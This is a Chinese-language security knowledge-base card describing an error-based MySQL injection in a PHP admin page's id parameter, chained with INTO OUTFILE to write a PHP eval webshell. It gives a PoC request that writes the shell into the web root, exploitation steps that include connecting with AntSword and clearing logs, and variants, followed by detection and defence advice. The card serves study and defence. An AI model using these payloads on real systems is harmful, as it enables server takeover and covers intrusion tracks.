---
id: web-generic-sqli-error-based-into-outfile-phpstudy-webshell
title: 报错回显注入点 id 单引号拼接 INTO OUTFILE 直接写 Webshell
type: scenario
domain: web
path: web/generic/sqli
technique: error-based-sqli-into-outfile-webshell
aliases:
- 报错注入 INTO OUTFILE
- id 单引号拼接注入写马
- mysql_error 报错回显注入
- editcolumn 注入
- phpstudy secure_file_priv 写 shell
tags:
- sqli
- php
- mysql
- into-outfile
- webshell
- error-based
- phpstudy
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V725
  verified_at: '2026-11-14T03:44:17+08:00'
  notes: 已对照原文与16图核对：09图 editcolumn.php 源码 SELECT * FROM nav WHERE id='$id' + mysql_query or die(mysql_error()) 报错回显、10-13图 my.ini secure_file_priv='' 清空前后对比、14图浏览器注入URL、15图 shell.php 写入、16图蚁剑连接均与卡一致；dedup 除自身外无重复（LIKE-UNION/ORDER BY/文件名子句/直接登录写马等均 related）。修正：将「写入内容来源」改为 INTO OUTFILE 导出 SELECT 结果集的准确表述，并给出无 UNION 列数匹配的等价写法与 sql_mode/magic_quotes_gpc 调整提示。未验证点：原文展示的 payload 引号闭合在默认 sql_mode 下无法直接解析，PoC 未本机复跑；原文未给组件受影响版本（phpstudy 自建环境），不设 versions。
---

## 一句话结论

当 PHP 代码把 `id` 直接拼进 `SELECT * FROM nav WHERE id='$id'` 且用 `mysql_error()` 回显报错时，攻击者可用单引号/逗号闭合在查询尾部追加 `INTO OUTFILE '路径'`，把 `<?php @eval($_POST[...]);?>` 写入 Web 根目录的 .php 文件；前提是 MySQL 的 `secure_file_priv` 为空（允许任意路径写）且数据库账号有 FILE 权限。

## 原理

- **注入点**：`$query = "SELECT * FROM nav WHERE id='$id'";` `mysql_query($query) or die('SQL语句有误：'.mysql_error());`——`id` 未做类型/引号过滤，`'` 可直接闭合字符串字面量；`mysql_error()` 把完整错误打印到页面，注入回显极好，便于调试 payload。
- **INTO OUTFILE 写文件**：MySQL 的 `SELECT ... INTO OUTFILE 'path'` 会把结果集写入服务器文件系统；只要 payload 能把 `<?php ...?>` 作为一个字符串值放入查询并在尾部闭合 `INTO OUTFILE 'Web 路径'`，导出的文件即含 PHP 代码，访问即执行。
- **写入内容来源**：MySQL 的 `INTO OUTFILE` 导出的是 `SELECT` 结果集（按行、字段以制表符分隔）。原文 payload 形如 `1,"<?php@eval($_POST['attack']);?>"into outfile'C:\...\shell.php'#`，把 PHP 代码串接在 `id` 值后并追加 OUTFILE 子句，靠 `mysql_error()` 报错回显逐次微调引号；不依赖 UNION 列数匹配的等价写法还有 `id=1' into outfile '路径'#`（导出命中行，行内字段需含代码）或在 OUTFILE 后追加 `FIELDS/LINES TERMINATED BY '<代码>'`。闭合方式必须按目标 SQL 语句、`sql_mode` 与 PHP 转义环境（如 magic_quotes_gpc）调整。
- **`secure_file_priv` 决定能否写**：MySQL 5.7+ 默认 `secure_file_priv` 为 NULL（禁止任意路径导出）或限定目录；原文先在自己的 phpstudy 环境把 my.ini 中 `secure_file_priv=''`（空字符串=不限制路径）并重启，使 `show global variables like '%secure%'` 中 `secure_file_priv` 显示为空。实战中若该值受限于 Web 目录外或为 NULL，需要换 general_log/slow_query_log 写马等替代。
- **为什么能成链**：写出的 shell.php 位于 Web 根（原文 C:\phpstudy_pro\WWW\www.xionghai.com\shell.php），Apache 解析 .php，`@eval($_POST['attack'])` 以 POST 参数执行任意 PHP 代码，蚁剑可直接连接（连接 127.0.0.1 验证成功）。

## 触发条件

- 存在字符串拼接的 SQL 注入点（本文为后台 admin/files/editcolumn.php 的 `id` 参数，type=1/2 两个分支均可注入）。
- 数据库账号有 FILE 权限；`secure_file_priv` 为空或允许目标 Web 目录（原文目标环境限制为空）。
- MySQL 与 Web 同机或可写目标 Web 目录；目标 .php 文件尚不存在（OUTFILE 不能覆盖）。
- 攻击者能访问目标 Web 目录下写入的文件（或已知 Web 根路径）。

## 利用步骤

1. 确认注入：`/admin/?r=editcolumn&type=1&id=1'` 观察 `SQL语句有误：...` 报错回显；对照 `id=1` 正常返回。
2. 检查写文件前提：`show global variables like '%secure%'`（若可 SQL 执行/有数据库权限）；确认 require_secure_transport OFF、secure_file_priv 为空。
3. 构造写马 payload，通过 id 参数闭合并追加 `into outfile '<Web根>\shell.php'`，PHP 代码用 `<?php@eval($_POST['attack']);?>`（原文形式；注意 URL 编码换行与引号）。
4. 访问 `http://target/shell.php` 并用 `attack=phpinfo();` POST 验证执行。
5. 用蚁剑连接 shell.php 管理文件/执行命令；清理注入尝试日志与测试文件。

## PoC

```text
GET /admin/?r=editcolumn&type=1&id=1,"<?php@eval($_POST['attack']);?>"into outfile'C:\phpstudy_pro\WWW\www.xionghai.com\shell.php'# HTTP/1.1
Host: www.xionghai.com
```

说明：原文实测写入 `C:\phpstudy_pro\WWW\www.xionghai.com\shell.php` 并从文件管理器确认（1KB），蚁剑连接成功；PoC 未在本机执行。引号/逗号/注释符需按实际 SQL 语句与 sql_mode 调整（例如 `-- -` 或 `#` 注释尾部）。

## 变体与关联

- 变体：`INTO DUMPFILE`（单行、无字段分隔）、`LINES TERMINATED BY` 子句写马、general_log/slow_query_log 写马（secure_file_priv 受限时）。
- 关联：[[web-generic-sqli-php-like-double-quote-union-outfile]]（UNION SELECT + INTO OUTFILE）、[[web-generic-sqli-order-by-into-outfile-filename-webshell]]（ORDER BY 注入写文件）、[[web-generic-sqli-mysql-outfile-filename-clause-injection]]（OUTFILE 文件名子句注入）；本卡是「单引号字符串拼接注入点直接 INTO OUTFILE」的基础形态。
- 关联：写马成功后用蚁剑管理，见文件管理器类卡；同文另有文件包含日志投毒链。
- 边界：`secure_file_priv=NULL` 或受限目录、数据库无 FILE 权限、Web 目录不可写、目标文件已存在、WAF 拦截 `into outfile` 时失效。

## 检测与防御

- 检测：请求参数（尤其 id/排序/搜索）出现 `into outfile`、`into dumpfile`、`<?php`、`eval(`；MySQL 错误日志/审计出现 OUTFILE 语句；Web 根目录新增 .php 文件且访问时间紧随可疑请求；`secure_file_priv` 被改为空。
- 检测：`show global variables`/my.ini 变更；数据库账号 FILE 权限被使用。
- 防御：SQL 全部参数化（`id` 转 int 或预处理绑定）；数据库账号最小权限、不授予 FILE；`secure_file_priv` 设为固定受限目录或 NULL（空字符串=不限，绝不能用于生产）；Web 根目录对数据库进程不可写；部署 WAF 规则拦截 OUTFILE/DUMPFILE 关键字。
